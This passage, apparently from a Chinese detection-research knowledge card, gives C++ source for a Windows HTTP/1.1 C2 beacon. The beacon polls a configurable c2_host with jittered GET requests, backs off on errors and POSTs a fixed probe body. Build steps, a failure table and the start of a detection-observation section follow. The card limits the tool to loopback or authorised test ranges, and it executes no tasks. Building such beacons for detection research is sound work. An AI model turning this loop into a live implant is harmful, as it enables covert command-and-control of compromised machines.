  std::string v; if (lookup_layer(cli, key, json, true, v, macro_default) < 0) bad = true; return v;
}
bool resolve_u32(const CliOverrides& cli, const std::string& key,
                 const std::map<std::string, JVal>& json, uint32_t macro_default, uint32_t& out, bool& bad) {
  std::string v; int st = lookup_layer(cli, key, json, false, v, macro_default);
  if (st < 0) { bad = true; return false; }
  if (st == 0) { out = macro_default; return true; }
  return parse_u32_strict(v, out);
}
Failure load_and_merge_config(Config& cfg, const CliOverrides& cli) {
  std::map<std::string, JVal> json;
  // 显式配置路径不存在/不可读按 E_ARG(1)；默认路径不存在则跳过文件层。
  FILE* fp = std::fopen(cfg.config_path.c_str(), "rb");
  if (fp == nullptr) {
    if (cfg.config_explicit) return make_fail(1, "E_ARG", "explicit config file not found or unreadable");
  } else {
    std::vector<char> raw; char buf[4096]; size_t n = 0;
    while ((n = std::fread(buf, 1, sizeof(buf), fp)) > 0) {
      raw.insert(raw.end(), buf, buf + n);
      if (raw.size() > kMaxConfigBytes) { std::fclose(fp); return make_fail(3, "E_VERIFY", "config exceeds 1 MiB"); }
    }
    bool read_err = std::ferror(fp) != 0; std::fclose(fp);
    if (read_err) return make_fail(3, "E_VERIFY", "config read error");
    std::string perr;
    if (!JsonObjParser(std::string(raw.begin(), raw.end())).parse(json, perr))
      return make_fail(3, "E_VERIFY", perr);
  }
  bool bad = false;
  cfg.host = resolve_text(cli, "c2_host", json, CSKF_C2_HOST_DEFAULT, bad);
  cfg.uri_get = resolve_text(cli, "uri_get", json, CSKF_URI_GET_DEFAULT, bad);
  cfg.uri_post = resolve_text(cli, "uri_post", json, CSKF_URI_POST_DEFAULT, bad);
  cfg.user_agent = resolve_text(cli, "user_agent", json, CSKF_USER_AGENT_DEFAULT, bad);
  uint32_t port = 0, interval = 0, jitter = 0, cto = 0, mbo = 0, max_polls = 0;
  if (!resolve_u32(cli, "c2_port", json, CSKF_C2_PORT_DEFAULT, port, bad) ||
      !resolve_u32(cli, "beacon_interval", json, CSKF_BEACON_INTERVAL_DEFAULT, interval, bad) ||
      !resolve_u32(cli, "jitter", json, CSKF_JITTER_DEFAULT, jitter, bad) ||
      !resolve_u32(cli, "connect_timeout_ms", json, CSKF_CONNECT_TIMEOUT_MS_DEFAULT, cto, bad) ||
      !resolve_u32(cli, "max_backoff_ms", json, CSKF_MAX_BACKOFF_MS_DEFAULT, mbo, bad) ||
      !resolve_u32(cli, "max_polls", json, "0", max_polls, bad) || bad)
    return make_fail(3, "E_VERIFY", "numeric config field type mismatch or malformed");
  cfg.port = static_cast<uint16_t>(port); cfg.beacon_interval = interval;
  cfg.jitter = static_cast<int>(jitter); cfg.connect_timeout_ms = cto;
  cfg.max_backoff_ms = mbo; cfg.max_polls = max_polls;
  // 最终语义校验：非法值统一 E_ARG(1)。
  if (cfg.host.empty() || cfg.host.size() > 253 || cfg.host.compare(0, 7, "http://") == 0 ||
      cfg.host.find(':') != std::string::npos || cfg.host.find('/') != std::string::npos ||
      cfg.host.front() == '.' || cfg.host.back() == '.' || cfg.host.find("..") != std::string::npos)
    return make_fail(1, "E_ARG", "invalid c2_host");
  for (char c : cfg.host)
    if (!std::isalnum(static_cast<unsigned char>(c)) && c != '.' && c != '-')
      return make_fail(1, "E_ARG", "invalid character in c2_host");
  auto valid_uri = [](const std::string& u) {
    if (u.empty() || u.size() > 256 || u[0] != '/' || u.find("//") != std::string::npos) return false;
    for (char c : u) {
      bool okc = std::isalnum(static_cast<unsigned char>(c)) || c == '.' || c == '_' ||
                 c == '~' || c == '/' || c == '-';
      if (!okc) return false;
    }
    return true;
  };
  if (!valid_uri(cfg.uri_get) || !valid_uri(cfg.uri_post)) return make_fail(1, "E_ARG", "invalid uri");
  if (cfg.user_agent.empty() || cfg.user_agent.size() > 128) return make_fail(1, "E_ARG", "user_agent length");
  for (unsigned char c : cfg.user_agent)
    if (c < 0x20 || c > 0x7E) return make_fail(1, "E_ARG", "user_agent illegal char or CR/LF injection");
  if (port < 1 || port > 65535 || interval < 1 || interval > 86400 || jitter > 90 ||
      cto < 100 || cto > 60000 || mbo < 1000 || mbo > 300000)
    return make_fail(1, "E_ARG", "numeric config out of range");
  return ok();
}

// 六、HTTP/1.1 请求拼装（固定头顺序，作为检测观测依据）
// RFC 9112 §3.2：非默认端口的 Host 必须带 ":端口"；清单行 <C2_HOST> 是简写。
std::string host_header(const Config& cfg) { return cfg.host + ":" + std::to_string(cfg.port); }
std::string build_get_request(const Config& cfg) {
  return "GET " + cfg.uri_get + " HTTP/1.1\r\nHost: " + host_header(cfg) +
         "\r\nUser-Agent: " + cfg.user_agent + "\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n";
}
// 固定探测体，不是 D03 信封；不携带真实任务、会话或凭据。
std::string build_probe_body(uint32_t round) {
  return "{\"probe\":\"raw-http11-beacon\",\"round\":" + std::to_string(round) + "}";
}
std::string build_post_request(const Config& cfg, const std::string& body) {
  return "POST " + cfg.uri_post + " HTTP/1.1\r\nHost: " + host_header(cfg) +
         "\r\nUser-Agent: " + cfg.user_agent + "\r\nAccept: */*\r\nConnection: keep-alive\r\n"
         "Content-Type: application/json;charset=utf-8\r\nContent-Length: " +
         std::to_string(body.size()) + "\r\n\r\n" + body;
}
```
```cpp
// 原始HTTP11_beacon.cpp 第 4/6 段：RAII 守卫、非阻塞 connect 与带缓冲的 recv 读取器
// 七、RAII 守卫：所有错误分支返回都保证 closesocket 与 WSACleanup。
struct WsaGuard { bool started = false; ~WsaGuard() { if (started) WSACleanup(); } };
struct SocketGuard {
  SOCKET s = INVALID_SOCKET;
  explicit SocketGuard(SOCKET v = INVALID_SOCKET) : s(v) {}
  ~SocketGuard() { close(); }
  SocketGuard(const SocketGuard&) = delete; SocketGuard& operator=(const SocketGuard&) = delete;
  SocketGuard(SocketGuard&& o) noexcept : s(o.s) { o.s = INVALID_SOCKET; }
  SocketGuard& operator=(SocketGuard&& o) noexcept { if (this != &o) { close(); s = o.s; o.s = INVALID_SOCKET; } return *this; }
  bool valid() const { return s != INVALID_SOCKET; }
  void close() { if (s != INVALID_SOCKET) { closesocket(s); s = INVALID_SOCKET; } }
};
struct AddrInfoGuard {
  addrinfo* p = nullptr;
  explicit AddrInfoGuard(addrinfo* v = nullptr) : p(v) {}
  ~AddrInfoGuard() { if (p != nullptr) freeaddrinfo(p); }
  AddrInfoGuard(const AddrInfoGuard&) = delete; AddrInfoGuard& operator=(const AddrInfoGuard&) = delete;
};

// 八、非阻塞 connect + select + SO_ERROR，切回阻塞后设 SO_RCVTIMEO/SO_SNDTIMEO。
SocketGuard connect_tcp(const Config& cfg, std::string& remote, Failure& fail) {
  fail = ok();
  addrinfo hints {}, *raw = nullptr;
  hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM; hints.ai_protocol = IPPROTO_TCP;
  char port_str[16]; std::snprintf(port_str, sizeof(port_str), "%u", static_cast<unsigned>(cfg.port));
  int gai = getaddrinfo(cfg.host.c_str(), port_str, &hints, &raw);
  if (gai != 0 || raw == nullptr) {
    fail = make_fail(2, "E_NET", std::string("getaddrinfo: ") + gai_strerrorA(gai)); return SocketGuard();
  }
  AddrInfoGuard ai(raw);
  SOCKET fd = socket(raw->ai_family, SOCK_STREAM, IPPROTO_TCP);  // AF_INET/SOCK_STREAM/IPPROTO_TCP
  if (fd == INVALID_SOCKET) { fail = from_wsa(WSAGetLastError(), "socket"); return SocketGuard(); }
  SocketGuard guard(fd);
  char ip[INET_ADDRSTRLEN] = {0};
  remote = (getnameinfo(raw->ai_addr, raw->ai_addrlen, ip, sizeof(ip), nullptr, 0, NI_NUMERICHOST) == 0)
           ? std::string(ip) + ":" + port_str : cfg.host + ":" + port_str;
  u_long nb = 1;  // 非阻塞 connect，避免系统默认超时无法控制
  if (ioctlsocket(fd, FIONBIO, &nb) != 0) { fail = from_wsa(WSAGetLastError(), "ioctlsocket(FIONBIO=1)"); return SocketGuard(); }
  int cr = connect(fd, raw->ai_addr, static_cast<int>(raw->ai_addrlen)), wsa = WSAGetLastError();
  if (cr == SOCKET_ERROR && wsa != WSAEWOULDBLOCK && wsa != WSAEINPROGRESS) {
    fail = from_wsa(wsa, "connect"); return SocketGuard();
  }
  if (cr == SOCKET_ERROR) {
    fd_set wfds; FD_ZERO(&wfds); FD_SET(fd, &wfds);
    timeval tv { static_cast<long>(cfg.connect_timeout_ms / 1000),
                 static_cast<long>((cfg.connect_timeout_ms % 1000) * 1000) };
    int sel = select(0, nullptr, &wfds, nullptr, &tv);  // Windows 忽略第一参数
    if (sel == 0) { fail = make_fail(2, "E_TIMEOUT", "connect select timeout"); return SocketGuard(); }
    if (sel < 0) { fail = from_wsa(WSAGetLastError(), "select(connect)"); return SocketGuard(); }
    // 关键：select 可写只代表连接尝试完成，可能是失败；必须读 SO_ERROR。
    int so_err = 0, opt_len = sizeof(so_err);
    if (getsockopt(fd, SOL_SOCKET, SO_ERROR, reinterpret_cast<char*>(&so_err), &opt_len) != 0)
      fail = from_wsa(WSAGetLastError(), "getsockopt(SO_ERROR)");
    else if (so_err != 0) fail = from_wsa(so_err, "SO_ERROR(connect)");
    if (!is_ok(fail)) return SocketGuard();
  }
  // Windows 上 SO_RCVTIMEO/SO_SNDTIMEO 仅对阻塞套接口生效，故先切回阻塞（DWORD 毫秒）。
  u_long blocking = 0; DWORD io_ms = static_cast<DWORD>(cfg.connect_timeout_ms);
  if (ioctlsocket(fd, FIONBIO, &blocking) != 0 ||
      setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&io_ms), sizeof(io_ms)) != 0 ||
      setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, reinterpret_cast<const char*>(&io_ms), sizeof(io_ms)) != 0) {
    fail = from_wsa(WSAGetLastError(), "ioctlsocket/setsockopt(timeouts)"); return SocketGuard();
  }
  return guard;  // C++17 保证返回 prvalue 不触发拷贝/移动，FD 移交给调用方
}
// send 可能短写：循环推进偏移量直至全部发出；0 或 SOCKET_ERROR 均按网络/超时错误处理。
Failure send_all(SOCKET fd, const std::string& data) {
  for (size_t off = 0; off < data.size(); ) {
    int n = send(fd, data.data() + off, static_cast<int>(std::min<size_t>(data.size() - off, 65536)), 0);
    if (n > 0) { off += static_cast<size_t>(n); continue; }
    if (n == 0) return make_fail(2, "E_NET", "send returned 0");
    return from_wsa(WSAGetLastError(), "send");
  }
  return ok();
}

// 九、带缓冲的 recv 读取器：屏蔽 TCP 粘包与半包，统一按 CRLF 行或定长读取。
class HttpReader {
 public:
  explicit HttpReader(SOCKET fd) : fd_(fd) {}
  Failure read_crlf_line(std::string& line, size_t max_len = kMaxLineBytes) {
    line.clear();
    for (;;) {
      for (size_t i = pos_; i + 1 < buf_.size(); ++i) {
        if (buf_[i] == '\r' && buf_[i + 1] == '\n') {
          line.assign(buf_.data() + pos_, i - pos_); pos_ = i + 2; compact(); return ok();
        }
      }
      if (buf_.size() - pos_ > max_len + 2) return make_fail(3, "E_FRAME", "HTTP line exceeds limit");
      Failure f = append_more(); if (!is_ok(f)) return f;
    }
  }
  Failure read_exact(std::string& out, size_t n) {
    out.clear(); out.reserve(n);
    while (out.size() < n) {
      if (pos_ >= buf_.size()) { Failure f = append_more(); if (!is_ok(f)) return f; }
      size_t take = std::min(n - out.size(), buf_.size() - pos_);
      out.append(buf_.data() + pos_, take); pos_ += take; compact();
    }
    return ok();
  }
 private:
  SOCKET fd_; std::string buf_; size_t pos_ = 0;
  Failure append_more() {
    compact(); char tmp[kRecvChunkBytes];
    int n = recv(fd_, tmp, sizeof(tmp), 0);
    if (n > 0) { buf_.append(tmp, static_cast<size_t>(n)); return ok(); }
    if (n == 0) return make_fail(2, "E_NET", "peer closed (recv=0)");
    return from_wsa(WSAGetLastError(), "recv");
  }
  void compact() {
    if (pos_ == 0) return;
    if (pos_ >= buf_.size()) { buf_.clear(); pos_ = 0; }
    else if (pos_ >= 4096) { buf_.erase(0, pos_); pos_ = 0; }
  }
};
```
```cpp
// 原始HTTP11_beacon.cpp 第 5/6 段：HTTP/1.1 状态行、头部与体边界解析
// 十、HTTP/1.1 状态行、头部与体边界解析（RFC 9110/9112，D03 §4.1）
struct HttpResponse {
  int status = 0; std::string body;
  bool close_after = false, has_content_length = false, has_chunked = false;
};
std::string ascii_lower(std::string s) {
  for (char& c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
  return s;
}
void trim_ows(std::string& s) {  // 去除 HTTP 头值两端 OWS（SP/HTAB）
  size_t b = 0, e = s.size();
  while (b < e && (s[b] == ' ' || s[b] == '\t')) ++b;
  while (e > b && (s[e - 1] == ' ' || s[e - 1] == '\t')) --e;
  s = s.substr(b, e - b);
}
// chunked 逐块读：十六进制块长 + [;扩展] + CRLF + 数据 + CRLF，至 0 块与尾部 CRLF。
Failure read_chunked_body(HttpReader& reader, std::string& out) {
  for (;;) {
    std::string line, sz;
    Failure f = reader.read_crlf_line(line, 1024); if (!is_ok(f)) return f;
    auto semi = line.find(';'); sz = (semi == std::string::npos) ? line : line.substr(0, semi);  // 忽略 chunk-ext
    trim_ows(sz);
    if (sz.empty() || sz.size() > 8) return make_fail(3, "E_FRAME", "invalid chunk size line");
    uint64_t chunk = 0;
    for (char c : sz) {
      int v = hex_digit(c);
      if (v < 0) return make_fail(3, "E_FRAME", "non-hex character in chunk size");
      chunk = chunk * 16 + static_cast<uint64_t>(v);
      if (chunk > kMaxResponseBytes) return make_fail(3, "E_FRAME", "chunk size exceeds cap");
    }
    if (chunk == 0) {  // 0 块后读 trailer 行直到空行 CRLF，不解释 trailer 内容
      for (;;) {
        std::string trailer;
        f = reader.read_crlf_line(trailer, kMaxLineBytes); if (!is_ok(f)) return f;
        if (trailer.empty()) return ok();
        if (trailer.find_first_of("\r\n") != std::string::npos) return make_fail(3, "E_FRAME", "bare CR/LF in trailer");
      }
    }
    if (out.size() + static_cast<size_t>(chunk) > kMaxResponseBytes)
      return make_fail(3, "E_FRAME", "chunked body exceeds cap");
    std::string part, end_line;
    f = reader.read_exact(part, static_cast<size_t>(chunk)); if (!is_ok(f)) return f;
    out.append(part);
    f = reader.read_crlf_line(end_line, 4); if (!is_ok(f)) return f;  // 每块数据后必须恰为 CRLF
    if (!end_line.empty()) return make_fail(3, "E_FRAME", "missing CRLF after chunk data");
  }
}
Failure parse_response(HttpReader& reader, HttpResponse& resp) {
  std::string line, content_length;
  Failure f = reader.read_crlf_line(line); if (!is_ok(f)) return f;
  if (line.find_first_of("\r\n") != std::string::npos) return make_fail(3, "E_FRAME", "bare CR/LF in status line");
  // 状态行形如 "HTTP/1.1 200 OK"：版本 + 单空格 + 3 位状态码 + 可选原因短语。
  if (line.compare(0, 7, "HTTP/1.") != 0 || line.size() < 12 || line[7] < '0' || line[7] > '9' ||
      line[8] != ' ' || !std::isdigit(static_cast<unsigned char>(line[9])) ||
      !std::isdigit(static_cast<unsigned char>(line[10])) ||
      !std::isdigit(static_cast<unsigned char>(line[11])) ||
      (line.size() > 12 && line[12] != ' '))
    return make_fail(3, "E_VERIFY", "malformed HTTP status line");
  resp.status = (line[9] - '0') * 100 + (line[10] - '0') * 10 + (line[11] - '0');
  for (;;) {
    f = reader.read_crlf_line(line); if (!is_ok(f)) return f;
    if (line.empty()) break;  // 空行结束头部区
    if (line.find_first_of("\r\n") != std::string::npos) return make_fail(3, "E_FRAME", "bare CR/LF in header");
    auto colon = line.find(':');
    if (colon == std::string::npos || colon == 0) return make_fail(3, "E_FRAME", "malformed header line");
    // RFC 9112 §5.1：字段名与冒号之间不许空白。
    for (size_t i = 0; i < colon; ++i) {
      unsigned char c = static_cast<unsigned char>(line[i]);
      if (c <= 0x20 || c >= 0x7F || c == ':') return make_fail(3, "E_FRAME", "illegal header name");
    }
    std::string name = ascii_lower(line.substr(0, colon)), value = line.substr(colon + 1);
    trim_ows(value);
    if (name == "content-length") {
      if (value.empty()) return make_fail(3, "E_FRAME", "empty Content-Length");
      for (char c : value) if (c < '0' || c > '9') return make_fail(3, "E_FRAME", "non-digit Content-Length");
      if (resp.has_content_length && content_length != value) return make_fail(3, "E_FRAME", "conflicting Content-Length");
      content_length = value; resp.has_content_length = true;
    } else if (name == "transfer-encoding") {
      if (ascii_lower(value) != "chunked") return make_fail(3, "E_FRAME", "unsupported Transfer-Encoding");
      resp.has_chunked = true;
    } else if (name == "connection") {
      if (ascii_lower(value).find("close") != std::string::npos) resp.close_after = true;
    }
  }
  if (resp.has_chunked && resp.has_content_length)
    return make_fail(3, "E_FRAME", "both Transfer-Encoding and Content-Length present");
  if (resp.status == 204 || resp.status == 304) return ok();  // RFC 9110：无体
  if (resp.has_chunked) return read_chunked_body(reader, resp.body);
  if (resp.has_content_length) {
    uint64_t len = 0;
    for (char c : content_length) len = len * 10 + static_cast<uint64_t>(c - '0');
    if (len > kMaxResponseBytes) return make_fail(3, "E_FRAME", "Content-Length exceeds cap");
    return reader.read_exact(resp.body, static_cast<size_t>(len));
  }
  return ok();  // 无 CL 且无 TE：不支持 close-delimited 体，视为空体避免 keep-alive 下阻塞
}
// HTTP 状态码按 D02 第 5.2 节归类；401/403 由主流程视作致命权限错误。
Failure classify_status(int status) {
  if (status == 200 || status == 204 || status == 304) return ok();
  if (status == 401) return make_fail(4, "E_AUTH", "HTTP 401");
  if (status == 403) return make_fail(4, "E_PERM", "HTTP 403");
  if (status == 404) return make_fail(1, "E_NOT_FOUND", "HTTP 404");
  if (status == 413) return make_fail(3, "E_FRAME", "HTTP 413");
  if (status == 429) return make_fail(2, "E_RATE_LIMIT", "HTTP 429");
  if (status >= 500 && status <= 599) return make_fail(2, "E_INTERNAL", "HTTP 5xx");
  if (status >= 300 && status <= 399) return make_fail(3, "E_VERIFY", "redirect not followed");
  return make_fail(3, "E_VERIFY", "HTTP 4xx or unexpected status");
}
```
```cpp
// 原始HTTP11_beacon.cpp 第 6/6 段：休眠、jitter、退避与主循环
// 十一、休眠、jitter 与 1s/2s/4s 指数退避
void wait_ms(uint64_t ms) {
  while (ms > 0 && !g_stop.load()) { DWORD slice = static_cast<DWORD>(std::min<uint64_t>(ms, kSleepSliceMs)); Sleep(slice); ms -= slice; }
}
uint64_t jitter_interval_ms(const Config& cfg, std::mt19937& rng) {
  std::uniform_int_distribution<int> dist(100 - cfg.jitter, 100 + cfg.jitter);
  return static_cast<uint64_t>(static_cast<double>(cfg.beacon_interval) * 1000.0 * dist(rng) / 100.0);
}
// fail_streak=1,2,3 -> 1000,2000,4000...；上限 <MAX_BACKOFF_MS>；退避不加 jitter。
uint64_t backoff_ms(const Config& cfg, uint32_t fail_streak) {
  return std::min<uint64_t>(1000ULL << std::min<unsigned>(fail_streak - 1, 20), cfg.max_backoff_ms);
}
struct RoundResult { Failure fail = ok(); bool need_backoff = false; };

// 单轮：建连 -> GET -> 解析 -> 200 且连接保持时同连接 POST 回传 -> closesocket。
RoundResult run_round(const Config& cfg, uint32_t round) {
  RoundResult result;
  std::string remote; Failure fail;
  auto bail = [&](const char* ev, const char* msg, const Failure& f, bool backoff) {
    log_line("ERROR", ev, f.rc, msg, &f, remote, 0, -1);
    result.fail = f; result.need_backoff = backoff;
  };
  uint64_t t0 = now_ms();
  SocketGuard sock = connect_tcp(cfg, remote, fail);
  long long connect_ms = static_cast<long long>(now_ms() - t0);
  if (!sock.valid()) { bail("connect.failed", "connect failed", fail, true); return result; }
  log_line("INFO", "connect.ok", 0, "connected", nullptr, remote, 0, connect_ms);
  uint64_t t1 = now_ms();
  std::string get_req = build_get_request(cfg);
  fail = send_all(sock.s, get_req);
  if (!is_ok(fail)) { bail("beacon.send", "GET send failed", fail, true); return result; }
  log_line("INFO", "beacon.sent", 0, "GET request sent", nullptr, remote, static_cast<long long>(get_req.size()), static_cast<long long>(now_ms() - t1));
  HttpReader reader(sock.s);
  HttpResponse resp;
  fail = parse_response(reader, resp);
  if (!is_ok(fail)) { bail("http.parse", "response parse failed", fail, true); return result; }
  // 单轮解析失败只丢弃本轮，不退出主循环；关闭连接后退避重连。
  Failure status = classify_status(resp.status);
  char msg[96];
  std::snprintf(msg, sizeof(msg), "HTTP %d, body %zu bytes", resp.status, resp.body.size());
  log_line(status.rc == 0 ? "INFO" : "WARN", "http.status", status.rc, msg,
           status.rc == 0 ? nullptr : &status, remote, static_cast<long long>(resp.body.size()), static_cast<long long>(now_ms() - t1));
  if (status.rc == 4) { result.fail = status; return result; }  // 401/403 致命
  result.fail = status;
  result.need_backoff = (status.rc == 2);  // 429/5xx 退避；4xx 按正常周期
  if (resp.status == 200 && !resp.close_after) {
    uint64_t t2 = now_ms();
    std::string post_req = build_post_request(cfg, build_probe_body(round));
    fail = send_all(sock.s, post_req);
    if (!is_ok(fail)) { bail("post.send", "POST send failed", fail, true); return result; }
    log_line("INFO", "result.sent", 0, "POST probe sent", nullptr, remote, static_cast<long long>(post_req.size()), static_cast<long long>(now_ms() - t2));
    HttpResponse post_resp;
    fail = parse_response(reader, post_resp);
    if (!is_ok(fail)) { bail("post.parse", "POST response parse failed", fail, true); return result; }
    Failure pstat = classify_status(post_resp.status);
    std::snprintf(msg, sizeof(msg), "POST HTTP %d, body %zu bytes", post_resp.status, post_resp.body.size());
    log_line(pstat.rc == 0 ? "INFO" : "WARN", "result.status", pstat.rc, msg,
             pstat.rc == 0 ? nullptr : &pstat, remote, static_cast<long long>(post_resp.body.size()), static_cast<long long>(now_ms() - t2));
    if (pstat.rc == 4) { result.fail = pstat; result.need_backoff = false; return result; }
    if (pstat.rc == 2) result.need_backoff = true;
  }
  return result;  // 离开作用域时 SocketGuard 自动 closesocket
}

}  // namespace

int main(int argc, char** argv) {
  Config cfg; CliOverrides cli; std::string detail;
  CliResult cr = parse_cli(argc, argv, cfg, cli, detail);
  if (cr == CliResult::Help) { print_usage(); return 0; }
  if (cr == CliResult::Error) {
    Failure f = make_fail(1, "E_ARG", detail);
    log_line("ERROR", "config.loaded", 1, detail, &f); return 1;
  }
  Failure cfg_fail = load_and_merge_config(cfg, cli);
  if (!is_ok(cfg_fail)) { log_line("ERROR", "config.loaded", cfg_fail.rc, cfg_fail.detail, &cfg_fail); return cfg_fail.rc; }
  log_line("INFO", "config.loaded", 0, "config merged");
  // --selftest：只打印完整拼装的请求文本，不建连、不调用 WSAStartup。
  if (cfg.selftest) {
    std::string get_req = build_get_request(cfg), post_req = build_post_request(cfg, build_probe_body(1));
    std::printf("=== GET %s (%zu bytes, selftest: no connection) ===\n%s", cfg.uri_get.c_str(), get_req.size(), get_req.c_str());
    std::printf("=== POST %s (%zu bytes, selftest: no connection) ===\n%s", cfg.uri_post.c_str(), post_req.size(), post_req.c_str());
    log_line("INFO", "selftest.print", 0, "request text printed; no socket created",
             nullptr, "", static_cast<long long>(get_req.size() + post_req.size()));
    return 0;
  }
  WsaGuard wsa; WSADATA wsa_data {};
  int startup = WSAStartup(MAKEWORD(2, 2), &wsa_data);
  if (startup != 0 || LOBYTE(wsa_data.wVersion) != 2 || HIBYTE(wsa_data.wVersion) != 2) {
    Failure f = make_fail(2, "E_NET", "WSAStartup(MAKEWORD(2,2)) failed");
    log_line("ERROR", "wsa.startup", 2, f.detail, &f); return 2;
  }
  wsa.started = true; SetConsoleCtrlHandler(console_ctrl_handler, TRUE);
  std::mt19937 rng(std::random_device{}());
  uint32_t round = 0, fail_streak = 0;
  while (!g_stop.load()) {
    if (cfg.max_polls != 0 && round >= cfg.max_polls) break;
    RoundResult res = run_round(cfg, ++round);
    if (res.fail.rc == 4) { log_line("ERROR", "beacon.stop", 4, "auth/permission rejected", &res.fail); return 4; }
    uint64_t wait = res.need_backoff ? backoff_ms(cfg, ++fail_streak) : (fail_streak = 0, jitter_interval_ms(cfg, rng));
    char msg[96];
    if (res.need_backoff) {
      std::snprintf(msg, sizeof(msg), "backoff %u ms (streak=%u)", static_cast<unsigned>(wait), fail_streak);
      log_line("WARN", "beacon.backoff", res.fail.rc, msg, res.fail.rc == 0 ? nullptr : &res.fail, "", -1, static_cast<long long>(wait));
    } else {
      std::snprintf(msg, sizeof(msg), "interval sleep %u ms", static_cast<unsigned>(wait));
      log_line("INFO", "beacon.sleep", 0, msg, nullptr, "", -1, static_cast<long long>(wait));
    }
    wait_ms(wait);
  }
  log_line("INFO", "beacon.stop", 0, "stopped cleanly");
  return 0;  // WsaGuard 自动 WSACleanup
}
```
条件：仅连接本地回环或已授权隔离靶场自建明文 HTTP 服务；`--selftest` 不建连；不执行任何任务、不写入真实地址或凭据，编译产物不提交。
检测/噪声：周期性明文 HTTP GET、固定 UA 与头顺序、可选 POST 回传；具体事件与字段见「对应检测观测」，库内规则需按环境白名单核对误报。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /link ws2_32.lib 原始HTTP11_beacon.cpp`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；源码内亦有 `#pragma comment(lib, "ws2_32.lib")`，输出 `原始HTTP11_beacon.exe`，编译产物不提交；编译期覆盖配置可用 `/DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\"` 等宏，写法见 D02 第 6.1 节）。

## 预期行为与失败分支

正常链路：`config.loaded` → `WSAStartup(MAKEWORD(2,2))` → `getaddrinfo(AF_INET)` → `socket(AF_INET,SOCK_STREAM,IPPROTO_TCP)` → 非阻塞 `connect` + `select(<CONNECT_TIMEOUT_MS>)` + `SO_ERROR` → 切回阻塞并设 `SO_RCVTIMEO`/`SO_SNDTIMEO` → `beacon.sent`（GET `<URI_GET>`）→ `http.status`（`204`/`304` 无体，或 `200` 读满 `Content-Length`/`chunked` 体）→ 若 `200` 且未 `Connection: close`，同连接 `result.sent`（POST `<URI_POST>` + `Content-Length`）并消费回执 → `closesocket` → `beacon.sleep`（`<BEACON_INTERVAL>` ± `<JITTER>`）进入下一轮。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `--selftest` | 打印参数或拼装请求文本；`--selftest` 不调用 `WSAStartup`、不建连 | 0 | `E_OK`（`selftest.print`） |
| 未知参数、缺值、配置字段缺失或格式/范围非法 | 立即退出 | 1 | `E_ARG`（`config.loaded`） |
| 显式 `--config` 路径不存在或不可读 | 立即退出 | 1 | `E_ARG` |
| 配置文件带 BOM、非 UTF-8、超 1 MiB、JSON 畸形、重复键、顶层非对象 | 立即退出 | 3 | `E_VERIFY`（`config.loaded`） |
| 数字字段写成字符串、环境变量数字解析失败 | 立即退出 | 3 | `E_VERIFY` |
| `WSAStartup(2,2)`、`getaddrinfo`、`socket`、`setsockopt` 失败 | 立即退出 | 2 | `E_NET`（`wsa.startup`） |
| 非阻塞 `connect` 超时（`select` 返回 0）或 `SO_ERROR != 0` | `closesocket`，按 1s/2s/4s 退避重连，不退出循环 | —（持续运行） | `E_TIMEOUT`/`E_NET`（`connect.failed`、`beacon.backoff`） |
| `send` 短写后继续循环；`send` 返回 0 或 `SOCKET_ERROR` | 关闭本轮连接，退避重连 | — | `E_NET`/`E_TIMEOUT`（`beacon.send`、`post.send`） |
| `recv` 返回 0（对端关闭）或 `SOCKET_ERROR`（含 `SO_RCVTIMEO` 超时） | 丢弃半包，`closesocket`，退避重连 | — | `E_NET`/`E_TIMEOUT`（`http.parse`、`post.parse`） |
| 状态行畸形、头行含裸 CR/LF、字段名非法、`Content-Length` 非十进制或重复冲突 | 单轮解析失败，只丢弃本轮，关闭连接并退避重连 | — | `E_VERIFY`/`E_FRAME`（`http.parse`） |
| 同时出现 `Transfer-Encoding` 与 `Content-Length`、非 `chunked` 编码、非法十六进制块长、块后缺 CRLF、体超上限 | 单轮解析失败，只丢弃本轮，关闭连接并退避重连 | — | `E_FRAME`（`http.parse`） |
| 响应 `204`/`304` | 视为无体，本轮成功，按 `interval ± jitter` 休眠 | — | `rc=0`（`http.status`） |
| 响应 `200` | 读满体并回传 POST 探测体；不执行响应内容 | — | `rc=0`（`http.status`、`result.status`） |
| 响应 `301`/`302`/`307`/`308` | 不跟随 `Location`，丢弃本轮，按正常周期继续 | — | `E_VERIFY`（`http.status`） |
| 响应 `400`/`404`/`413` | 按状态码分类记录，丢弃本轮，按正常周期继续 | — | `E_VERIFY`/`E_NOT_FOUND`/`E_FRAME` |
| 响应 `401`/`403` | 致命权限/鉴权失败，关闭连接并立即停止循环 | 4 | `E_AUTH`/`E_PERM`（`beacon.stop`） |
| 响应 `429`/`5xx` | 记录短码，按指数退避后重试，不退出循环 | — | `E_RATE_LIMIT`/`E_INTERNAL`（`beacon.backoff`） |
| `Connection: close` 且 `200` | 本轮关闭连接，不复用该连接发 POST，等待下一轮重连 | — | `rc=0`（`http.status`） |
| `--max-polls N` 达到 N 轮、Ctrl+C / Ctrl+Break | ≤200ms 内停止，`WsaGuard` 调 `WSACleanup` | 0 | `E_OK`（`beacon.stop`） |

保留的差异与边界（按 D03 §8.3 记录，不自行新增字段）：本卡按清单行发 `GET <URI_GET>`，而 D04 第 4 节 `/poll` 与 `/result` 均为 `POST`，且要求 Bearer 鉴权与 D03 信封；本卡不实现 `/register`、不解析 D03 `task` 信封、不使用 `<AUTH_TOKEN>`，POST 只回传固定探测 JSON，故与按 D04 实现的服务端不兼容。HTTP `chunked` 仅还原 HTTP 体，不替代 D03 信封 `seq`/`total` 分片。列表中的 5 个行内占位符尚未登记进 D02 第 2.2 节与 D18 术语表，写卡时回填。未用 MSVC `cl` 编译、未连接本地或靶场 HTTP 服务实测，证据状态为「文档核对」。

## 对应检测观测

以下观测点来自清单行、官方文档与库内检测资料的静态整理；本卡未在真实网络或 EDR 中采集，精确事件号、字段取值与命中条件需在隔离靶场按 D15/D16 核对后回填。

